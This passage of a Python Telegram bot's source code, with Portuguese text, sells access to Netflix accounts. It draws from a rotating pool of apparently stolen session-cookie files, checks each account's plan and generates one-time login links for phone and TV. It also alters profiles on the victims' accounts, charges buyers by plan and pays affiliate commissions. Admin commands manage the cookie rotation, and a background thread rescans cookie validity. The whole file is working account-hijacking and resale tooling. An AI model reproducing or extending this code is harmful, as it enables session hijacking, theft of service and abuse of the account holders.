                        plan_config['expected_plan'], lang_plan_type
                    )
                
                if not selected:
                    selected = cookie_rotator.get_random_cookie_by_plan_type(plan_config['expected_plan'])
                
                if not selected:
                    max_streams = plan_config.get('max_streams')
                    selected = cookie_rotator.get_random_cookie_by_streams(max_streams)
                
                if not selected:
                    return {"error": f"❌ Nenhuma conta {plan_display_name} disponivel"}
                
                if selected['name'] in already_tried:
                    continue
                already_tried.add(selected['name'])
                
                file_path = Path(selected['file'])
                if not file_path.exists():
                    cookie_rotator.remove_cookie(selected['name'])
                    continue
                
                file_content, error = read_cookie_file(file_path)
                if error:
                    continue

                # ============================================================
                # ✅ PATCH B: VALIDAR PLANO *ANTES* DE MEXER NO PERFIL
                # ============================================================
                is_valid_plan, plan_msg, acc_info = verify_account_plan_real(
                    file_content, plan_config['expected_plan']
                )
                
                if not is_valid_plan:
                    remove_invalid_cookie(file_path, f"Nao e {plan_display_name}: {plan_msg}")
                    continue
                
                if not acc_info:
                    acc_info = get_cookie_account_info(file_content)
                    if not acc_info:
                        remove_invalid_cookie(file_path, "Sem informacoes")
                        continue
                
                if plan_config.get('extra_validation'):
                    if not plan_config['extra_validation'](acc_info):
                        remove_invalid_cookie(file_path, f"Validacao extra falhou para {plan_display_name}")
                        continue

                # ============================================================
                # ✅ SÓ AGORA (conta validada) → GERENCIAR PERFIL
                # ============================================================
                perfil_info = None
                try:
                    cookie_dict_perfil = extract_cookie_dict(file_content)
                    if cookie_dict_perfil:
                        ok_perfil, info_perfil = criar_ou_atualizar_perfil(cookie_dict_perfil)
                        if ok_perfil:
                            perfil_info = info_perfil
                            acao = info_perfil.get('acao', '?')
                            safe_print(f"✅ Perfil '{NOME_PERFIL}': {acao} ({info_perfil.get('guid', '?')})")
                        else:
                            safe_print(f"⚠️ Perfil '{NOME_PERFIL}' falhou: {info_perfil}")
                except Exception as e:
                    safe_print(f"⚠️ Erro ao gerenciar perfil: {e}")
                    import traceback
                    traceback.print_exc()
                # ============================================================
                
                result, gen_err = generate_nftoken_link(file_content)
                if not result:
                    remove_invalid_cookie(file_path, f"Falha link: {gen_err}")
                    continue
                
                if not use_paid_link(user_id, amount):
                    return {"error": "use_failed"}
                
                tv_link = convert_to_tv_link(result['link'])
                devices = get_devices_count(file_content)
                locale_primary = acc_info.get('locale_primary', '')
                conta_nome = acc_info.get('first_name', 'N/A')
                telas = acc_info.get('max_streams', plan_config['max_streams'])
                
                record_link_generated(
                    user_id, result, tv_link, selected['name'], amount,
                    acc_info.get('plan', plan_display_name),
                    acc_info.get('max_streams', plan_config['max_streams']),
                    acc_info.get('first_name', 'N/A'),
                    acc_info.get('country', 'N/A'),
                    locale_primary, devices
                )
                
                cookie_rotator.add_valid_cookie(file_path, file_content, result, acc_info)
                
                ref = get_referrer_safe(user_id)
                if ref:
                    AffiliateManagerAdapter.add_commission(ref, amount, plan_config['commission_name'])
                
                # ============ MONTA FEEDBACK DO PERFIL ============
                if perfil_info:
                    acao = perfil_info.get('acao', '')
                    nome = perfil_info.get('nome', NOME_PERFIL)
                    if acao == "criado":
                        feedback_perfil = f"➕ Perfil criado: {nome}"
                    elif acao == "renomeado":
                        feedback_perfil = f"✏️ Perfil renomeado: {nome}"
                    elif acao == "idioma_atualizado_ultimo":
                        feedback_perfil = f"🌐 Idioma alterado do último perfil"
                    else:
                        feedback_perfil = f"👤 Perfil: {acao}"
                else:
                    feedback_perfil = f"⚠️ Perfil não alterado"

                resp = (
                    f"✅ LINK GERADO DEV: @script_amigo\n\n"
                    f"📱 PHONE:\n{result['link']}\n\n"
                    f"📺 TV:\n{tv_link}\n\n"
                    f"⏰ Expira: {result['expires']}\n"
                    f"🎞️ Plano: {acc_info.get('plan', plan_display_name)}\n"
                    f"👤 {feedback_perfil}\n"
                    f"🥰 OBRIGADO\n"
                    f".\n"
                )
                
                return {
                    "success": True, "response_text": resp, "account_info": acc_info,
                    "amount": amount, "locale_primary": locale_primary, "devices": devices,
                    "plan": acc_info.get('plan', plan_display_name), "link": result['link'],
                    "expires": result['expires'], "conta_nome": conta_nome, "telas": telas,
                    "plan_display": plan_display_name,
                    "perfil_feedback": feedback_perfil,
                }
            
            return {"error": f"❌ Nenhuma conta {plan_display_name} valida encontrada apos varias tentativas"}
        except Exception as e:
            return {"error": f"exception: {str(e)}"}
    
    result = await run_sync(sync_gen)
    if processing_msg:
        try:
            await processing_msg.delete()
        except:
            pass
    
    if result.get("success"):
        keyboard = [[InlineKeyboardButton("🔙 Voltar", callback_data="start")]]
        await send_message_safe(context, msg.chat_id, result["response_text"], InlineKeyboardMarkup(keyboard))
        acc_info = result.get("account_info", {})
        history_plan = plan_config.get('history_plan', plan_display_name)
        notify_plan = plan_config.get('notify_plan', plan_display_name)
        notify_lang = plan_config.get('notify_lang', 'EN')
        country_display = acc_info.get('country', 'N/A')
        if plan_config.get('country_override'):
            country_display = get_country_name(plan_config['country_override'])
        history_manager.add_link(
            user_id, history_plan, result.get("amount", amount),
            country_display, result.get("link", ""), time.time() + 86400
        )
        await notify_link_generated(
            context, user_id, username, first_name, notify_plan,
            result.get("amount", amount), country_display, notify_lang,
            result.get("devices", 0), result.get("conta_nome", 'N/A'),
            result.get("telas", '?')
        )
    elif result.get("error") == "insufficient":
        await handle_insufficient_balance(update, context, plan_display_name, amount)
    else:
        await send_message_safe(context, msg.chat_id, f"❌ {result.get('error', 'Erro desconhecido')}")

# ============ HANDLERS INDIVIDUAIS ============

async def gerar_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.callback_query:
        await update.callback_query.answer()
        msg = update.callback_query.message
    else:
        msg = update.message
    prices = get_netflix_prices()
    text = "🎬 **ESCOLHA SEU PLANO:**\n\n"
    text += f"🟦 Basic (1 tela) - R$ {prices.get('basic', BASIC_PRICE):.2f}\n"
    text += f"🟪 Standard (2 telas) - R$ {prices.get('standard', STANDARD_PRICE):.2f}\n"
    text += f"🟥 Premium (4 telas) - R$ {prices.get('premium', PREMIUM_PRICE):.2f}\n"
    text += f"🇧🇷 Premium PT (4 telas) - R$ {prices.get('premium_br', PREMIUM_BR_PRICE):.2f}\n"
    text += f"🇺🇸 Premium EN - R$ {prices.get('premium_en', PREMIUM_EN_PRICE):.2f}\n"
    text += f"🇪🇸 Premium ES - R$ {prices.get('premium_es', PREMIUM_ES_PRICE):.2f}"
    keyboard = [
        [InlineKeyboardButton("🟦 Basic (1 tela)", callback_data="basic_link")],
        [InlineKeyboardButton("🟪 Standard (2 telas)", callback_data="standard_link")],
        [InlineKeyboardButton("🟥 Premium (4 telas)", callback_data="premium_link")],
        [InlineKeyboardButton("🇧🇷 Premium PT (4 telas)", callback_data="premium_br_link")],
        [InlineKeyboardButton("🇺🇸 Premium EN", callback_data="premium_en_link")],
        [InlineKeyboardButton("🇪🇸 Premium ES", callback_data="premium_es_link")],
        [InlineKeyboardButton("🔙 Voltar", callback_data="start")]
    ]
    await send_message_safe(context, msg.chat_id, text, InlineKeyboardMarkup(keyboard), parse_mode="Markdown")

async def basic_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await generate_link_handler(update, context, 'basic')

async def standard_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await generate_link_handler(update, context, 'standard')

async def premium_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await generate_link_handler(update, context, 'premium')

async def premium_br_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await generate_link_handler(update, context, 'premium_br')

async def premium_en_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await generate_link_handler(update, context, 'premium_en')

async def premium_es_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await generate_link_handler(update, context, 'premium_es')

# ============ COMANDOS PARA GERENCIAR ÍNDICES ============

async def set_index_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    from config import ADMIN_ID
    if str(user_id) != str(ADMIN_ID):
        await update.message.reply_text("❌ Apenas administradores podem ajustar índices.")
        return
    args = context.args
    if len(args) != 2:
        await update.message.reply_text(
            "❌ Uso: /set_index <tela> <posição>\n\n"
            "Telas: 1, 2, 4, 4_br\n"
            "/set_index 1 50    # Basic\n"
            "/set_index 4_br 0  # Premium PT\n"
        )
        return
    stream = args[0]
    try:
        new_index = int(args[1])
    except ValueError:
        await update.message.reply_text("❌ A posição deve ser um número inteiro.")
        return
    if stream not in ['1', '2', '4', '4_br']:
        await update.message.reply_text("❌ Tela inválida. Use 1, 2, 4 ou 4_br.")
        return
    success = set_rotator_index(stream, new_index)
    if success:
        stats = cookie_rotator.get_stats()
        total = stats['by_stream'].get(stream, 0)
        await update.message.reply_text(
            f"✅ Índice ajustado!\n\n"
            f"📱 {stream} tela\n"
            f"└─ Nova posição: {new_index} ({new_index + 1}ª conta)\n"
            f"└─ Total: {total}"
        )
    else:
        await update.message.reply_text("❌ Falha ao ajustar índice.")

async def show_index_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    from config import ADMIN_ID
    if str(user_id) != str(ADMIN_ID):
        await update.message.reply_text("❌ Apenas administradores podem ver os índices.")
        return
    if not cookie_rotator:
        await update.message.reply_text("❌ CookieRotator não inicializado.")
        return
    indexes = load_rotator_indexes()
    stats = cookie_rotator.get_stats()
    text = "📊 **STATUS DOS ÍNDICES**\n\n"
    plan_names = {
        '1': '🟦 Basic (1 tela)', '2': '🟪 Standard (2 telas)',
        '4': '🟥 Premium (4 telas)', '4_br': '🇧🇷 Premium PT (4 telas)'
    }
    for stream in ['1', '2', '4', '4_br']:
        total = stats['by_stream'].get(stream, 0)
        current_idx = indexes.get(stream, 0)
        plan_name = plan_names.get(stream, f'{stream} tela')
        pct = (current_idx / total * 100) if total > 0 else 0
        text += f"**{plan_name}**\n"
        text += f"└─ Posição: **{current_idx}** ({current_idx + 1}ª conta)\n"
        text += f"└─ Total: **{total}** contas\n"
        text += f"└─ Progresso: **{pct:.1f}%**\n\n"
    text += "**🔮 PRÓXIMAS CONTAS**\n"
    for stream in ['1', '2', '4', '4_br']:
        next_cookie = cookie_rotator.get_next_cookie_preview(stream)
        if next_cookie:
            text += f"└─ {stream} tela: `{next_cookie}`\n"
        else:
            text += f"└─ {stream} tela: Nenhuma\n"
    await update.message.reply_text(text, parse_mode="Markdown")

async def advance_index_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    from config import ADMIN_ID
    if str(user_id) != str(ADMIN_ID):
        await update.message.reply_text("❌ Apenas administradores podem avançar índices.")
        return
    args = context.args
    if len(args) != 2:
        await update.message.reply_text("❌ Uso: /advance_index <tela> <passos>")
        return
    stream = args[0]
    try:
        steps = int(args[1])
    except ValueError:
        await update.message.reply_text("❌ Os passos devem ser um número inteiro.")
        return
    if stream not in ['1', '2', '4', '4_br']:
        await update.message.reply_text("❌ Tela inválida.")
        return
    new_index = advance_index(stream, steps)
    if new_index >= 0:
        stats = cookie_rotator.get_stats()
        total = stats['by_stream'].get(stream, 0)
        direction = "avançou" if steps > 0 else "retrocedeu"
        await update.message.reply_text(
            f"✅ Índice {direction}!\n\n"
            f"📱 {stream} tela\n"
            f"└─ Nova posição: {new_index} ({new_index + 1}ª conta)\n"
            f"└─ Total: {total}"
        )
    else:
        await update.message.reply_text("❌ Falha ao avançar índice.")

async def reset_index_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    from config import ADMIN_ID
    if str(user_id) != str(ADMIN_ID):
        await update.message.reply_text("❌ Apenas administradores podem resetar índices.")
        return
    if not cookie_rotator:
        await update.message.reply_text("❌ CookieRotator não inicializado.")
        return
    cookie_rotator.reset_round_robin()
    await update.message.reply_text(
        "🔄 Todos os índices resetados para 0!\n\n"
        "Use /show_index para ver o novo status."
    )

# ============ BACKGROUND CHECKER ============

def start_background_checker():
    def background_cookie_checker():
        time.sleep(5)
        try:
            safe_print("🔄 Iniciando verificação de contas em segundo plano...")
            scan_and_update_valid_cookies()
            if cookie_rotator:
                stats = cookie_rotator.get_stats()
                safe_print(f"✅ Verificação concluída: {stats['total_valid']} contas validas")
                safe_print(f"   📱 1 tela: {stats['by_stream']['1']} | "
                           f"2 telas: {stats['by_stream']['2']} | "
                           f"4 telas: {stats['by_stream']['4']} | "
                           f"4 telas PT: {stats['by_stream']['4_br']}")
        except Exception as e:
            safe_print(f"❌ Erro na verificação de contas: {e}")
    thread = threading.Thread(target=background_cookie_checker, daemon=True)
    thread.start()

start_background_checker()